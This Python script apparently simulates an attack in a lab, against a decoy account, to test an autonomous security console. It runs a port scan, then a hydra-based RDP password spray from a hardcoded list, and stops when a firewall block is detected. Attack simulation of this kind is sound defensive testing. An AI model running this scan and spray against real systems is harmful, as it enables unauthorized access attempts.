"""
simulate_attack.py
------------------
Scenario 1 (2026 Upgrade): ARTEX / FortiBleed Machine-Speed Recon & Credential Spray
MITRE ATT&CK: T1595 (Active Scanning) + T1110 (Brute Force)
Targets decoy service account `svc_demo` so real admin management remains intact.
"""

import os
import re
import sys
import time
import socket
import subprocess

VICTIM_MAC = "08-00-27-ab-ac-6d"
FALLBACK_IP = os.getenv("WIN_VICTIM_IP", "192.168.8.24")

SPRAY_PASSWORDS = [
    "AutumnSpray2026!",
    "CorpPass12345",
    "Welcome@2026",
    "ArtexAgent01!",
    "FortiBleed#99",
    "WinterSpray2026!",
    "ServiceAcc!2026",
    "AdminTemp@123",
]


def discover_victim_ip() -> str:
    if len(sys.argv) > 1 and sys.argv[1].strip():
        return sys.argv[1].strip()
    try:
        arp_out = subprocess.check_output("arp -a", shell=True, text=True, timeout=5)
        match = re.search(rf"(?m)^\s*(192\.168\.\d+\.\d+)\s+{re.escape(VICTIM_MAC)}", arp_out, re.IGNORECASE)
        if match:
            return match.group(1)
    except Exception:
        pass
    return FALLBACK_IP


def run_port_recon(victim_ip: str) -> None:
    ports = [21, 22, 135, 139, 445, 3389, 5985]
    print(f"[*] Phase A (MITRE T1595): ARTEX-style Automated Recon sweep on {victim_ip}...")
    open_ports = []
    for port in ports:
        s = socket.socket()
        s.settimeout(0.4)
        rc = s.connect_ex((victim_ip, port))
        s.close()
        if rc == 0:
            open_ports.append(port)
    print(f"[+] Recon discovered exposed ports: {open_ports}")


def run_credential_spray(victim_ip: str, target_user: str = "svc_demo") -> None:
    print(f"[*] Phase B (MITRE T1110): Rapid RDP credential spray targeting '{target_user}' on {victim_ip}:3389...")
    for idx, pw in enumerate(SPRAY_PASSWORDS, 1):
        print(f"    [{idx}/{len(SPRAY_PASSWORDS)}] Spraying user '{target_user}' with candidate '{pw}'...")
        res = subprocess.run(
            ["wsl", "-e", "hydra", "-l", target_user, "-p", pw, "-t", "1", f"rdp://{victim_ip}"],
            capture_output=True,
            text=True,
        )
        # Check if autonomous firewall containment blocked port 3389 mid-spray
        probe = socket.socket()
        probe.settimeout(0.8)
        blocked = probe.connect_ex((victim_ip, 3389)) != 0
        probe.close()
        if blocked and idx >= 2:
            print("[!] Connection to RDP:3389 SEVERED mid-attack (Autonomous Firewall Block detected)!")
            break
        time.sleep(1.1)


if __name__ == "__main__":
    target_ip = discover_victim_ip()
    print("=" * 60)
    print("  SCENARIO 1: ARTEX / FortiBleed Recon & Credential Spray")
    print(f"  Target: win-victim-01 ({target_ip})")
    print("=" * 60)
    run_port_recon(target_ip)
    run_credential_spray(target_ip, target_user="svc_demo")
    print("[+] Scenario 1 execution finished! Check Autonomous SOC Console.")
